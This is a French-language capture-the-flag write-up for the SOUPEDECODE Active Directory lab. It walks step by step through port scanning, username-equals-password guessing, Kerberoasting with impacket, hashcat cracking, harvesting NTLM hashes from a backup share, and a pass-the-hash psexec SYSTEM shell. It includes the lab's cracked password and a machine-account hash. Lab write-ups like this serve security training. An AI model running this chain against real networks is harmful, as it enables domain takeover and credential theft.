# CTF SOUPEDECODE - Guide Complet

![SOUPEDECODE CTF](./Capture.PNG)

## 🎯 Objectif
Compromettre le domaine Active Directory SOUPEDECODE.LOCAL et obtenir les flags user.txt et root.txt

## 📋 Informations cible

- **IP**: <TARGET_IP>
- **Domaine**: SOUPEDECODE.LOCAL
- **OS**: Windows Server 2022 (DC01.SOUPEDECODE.LOCAL)

## 🛠️ Méthodologie officielle
1. **RID Cycling** → Découverte des utilisateurs
2. **Test username=password** → Credentials valides
3. **GetUserSPNs** → Extraction des hashes Kerberos
4. **Crackage** → Mot de passe du compte de service
5. **SMB Backup** → Accès au partage backup
6. **Pass-the-Hash** → Escalade avec hash machine
7. **PSExec** → Shell SYSTEM et flags

---

## 📝 ÉTAPES DÉTAILLÉES

### ÉTAPE 1: Reconnaissance initiale
```bash
# Scan des ports
nmap -sC -sV -A <TARGET_IP>

# Services découverts:
# - 88/tcp (Kerberos)
# - 135/tcp (RPC)
# - 139/tcp (NetBIOS)
# - 389/tcp (LDAP)
# - 445/tcp (SMB)
# - 464/tcp (Kerberos changepwd)
# - 593/tcp (RPC over HTTP)
# - 636/tcp (LDAPS)
# - 3268/tcp (Global Catalog)
# - 3269/tcp (Global Catalog SSL)
# - 3389/tcp (RDP)
# - 5985/tcp (WinRM)
```

### ÉTAPE 2: Configuration temps et résolution DNS
```bash
# CRITIQUE: Synchronisation Kerberos
echo "<TARGET_IP> soupedecode.local" >> /etc/hosts
sudo apt install ntpdate sntp -y
sudo sntp -sS soupedecode.local
```

### ÉTAPE 3: RID Cycling - Découverte utilisateurs
**⚠️ PROBLÈME RENCONTRÉ**: Metasploit smb_lookupsid échoue avec STATUS_ACCESS_DENIED

**✅ SOLUTION ALTERNATIVE**: Test username=password
```bash
# Test manuel avec credentials communs
smbclient -L //<TARGET_IP> -U 'ybob317%ybob317'
# ✅ SUCCÈS: ybob317:ybob317 fonctionne!
```

### ÉTAPE 4: Récupération user.txt
```bash
smbclient //<TARGET_IP>/Users -U 'ybob317%ybob317'
cd ybob317/Desktop
get user.txt
# ✅ Flag user récupéré: THM{...}
```

### ÉTAPE 5: GetUserSPNs - Extraction hashes Kerberos
```bash
# Téléchargement script
wget https://raw.githubusercontent.com/SecureAuthCorp/impacket/master/examples/GetUserSPNs.py
chmod +x GetUserSPNs.py

# Extraction des hashes TGS
GetUserSPNs.py soupedecode.local/ybob317:ybob317 -dc-ip <TARGET_IP> -request -output tickets.txt

# Résultat: 5 comptes de service avec hashes
```

### ÉTAPE 6: Crackage des hashes
**⚠️ PROBLÈME**: John the Ripper ne reconnait pas le format

**✅ SOLUTION**: Utiliser hashcat avec rockyou.txt
```bash
# Téléchargement wordlist
wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt

# Crackage avec hashcat
hashcat -m 13100 tickets.txt rockyou.txt --force

# ✅ RÉSULTAT: file_svc:Password123!!
```

### ÉTAPE 7: Accès partage backup
```bash
# Test accès avec compte service
smbclient //<TARGET_IP>/backup -U 'file_svc%Password123!!'

# Téléchargement fichier backup
get backup_extract.txt

# Contenu: 10 hashes NTLM de comptes machine
```

### ÉTAPE 8: Préparation Pass-the-Hash
```bash
# Extraction des noms d'utilisateurs
cat backup_extract.txt | cut -d ':' -f 1 > extract_users.txt

# Formatage des hashes
cat backup_extract.txt | cut -d ':' -f 4 | awk '{print "aad3b435b51404eeaad3b435b51404ee:"$1}' > extract_hashes.txt
```

### ÉTAPE 9: Test Pass-the-Hash avec netexec
**⚠️ PROBLÈME**: netexec non installé par défaut

**✅ SOLUTION**: Identifier le hash administrateur manuellement
```bash
# Test direct avec FileServer$ hash (trouvé dans backup_extract.txt)
python3 /usr/share/doc/python3-impacket/examples/psexec.py 'SOUPEDECODE.LOCAL/FileServer$'@<TARGET_IP> -hashes 'aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559'

# ✅ SUCCÈS: Shell SYSTEM obtenu!
```

### ÉTAPE 10: Récupération root.txt
```bash
# Depuis le shell psexec:
cd C:\Users\Administrator\Desktop
type root.txt

# Ou téléchargement via SMB:
smbclient //<TARGET_IP>/C$ -U 'SOUPEDECODE.LOCAL/FileServer$' --pw-nt-hash e41da7e79a4c76dbd9cf79d1cb325559
cd Users/Administrator/Desktop
get root.txt

# ✅ Flag root récupéré: THM{...}
```

---

## ❌ ERREURS COMMUNES ET SOLUTIONS

### 1. GetUserSPNs échoue
**Erreur**: `Kerberos SessionError`
**Cause**: Désynchronisation horaire
**Solution**: `sudo sntp -sS soupedecode.local`

### 2. PSExec - "shares not writable"
**Erreur**: `share 'ADMIN$' is not writable`
**Cause**: Privilèges insuffisants du compte
**Solution**: Utiliser hash machine au lieu de compte utilisateur

### 3. Hash format non reconnu
**Erreur**: John ne peut pas lire le format
**Cause**: Format Kerberos TGS
**Solution**: Utiliser hashcat -m 13100

### 4. Pass-the-Hash échoue
**Erreur**: `STATUS_LOGON_FAILURE`
**Cause**: Hash de compte machine au lieu d'administrateur
**Solution**: Tester tous les hashes ou identifier avec netexec

### 5. Connexion SMB avec hash
**Erreur**: Format du hash incorrect
**Cause**: Syntaxe --pw-nt-hash
**Solution**: `smbclient //IP/share -U 'DOMAIN/user$' --pw-nt-hash HASH`

---

## 🔑 POINTS CLÉS POUR LE SUCCÈS

1. **Synchronisation Kerberos obligatoire** - Toujours faire sntp en premier
2. **Alternative RID Cycling** - Test username=password si Metasploit bloqué
3. **Format des hashes** - Attention à la syntaxe pour hashcat
4. **Comptes machine** - Les hash $ peuvent avoir privilèges admin
5. **Patience** - Certains hash prennent du temps à tester

---

## 📊 TIMELINE COMPLÈTE

| Étape | Temps estimé | Outils principaux |
|-------|--------------|-------------------|
| Recon | 5-10 min | nmap, smbclient |
| RID Cycling | 15-30 min | Metasploit/manuel |
| GetUserSPNs | 5-10 min | impacket |
| Crackage | 10-60 min | hashcat |
| Backup access | 5 min | smbclient |
| Pass-the-Hash | 10-20 min | psexec |
| **TOTAL** | **50-135 min** | |

---

## 🏆 FLAGS OBTENUS

- **user.txt**: Obtenu via partage Users avec ybob317
- **root.txt**: Obtenu via shell SYSTEM avec FileServer$ hash

---

## 🛡️ LEÇONS APPRISES

1. **CTF restrictifs** - Certaines techniques classiques peuvent être bloquées
2. **Alternatives nécessaires** - Toujours avoir un plan B
3. **Méthodologie importante** - Suivre les étapes dans l'ordre exact
4. **Comptes machine** - Ne pas négliger les hash avec $
5. **Synchronisation critique** - Kerberos ne fonctionne pas sans sync temps

---

*Guide créé suite à la résolution complète du CTF SOUPEDECODE le 03/08/2025*
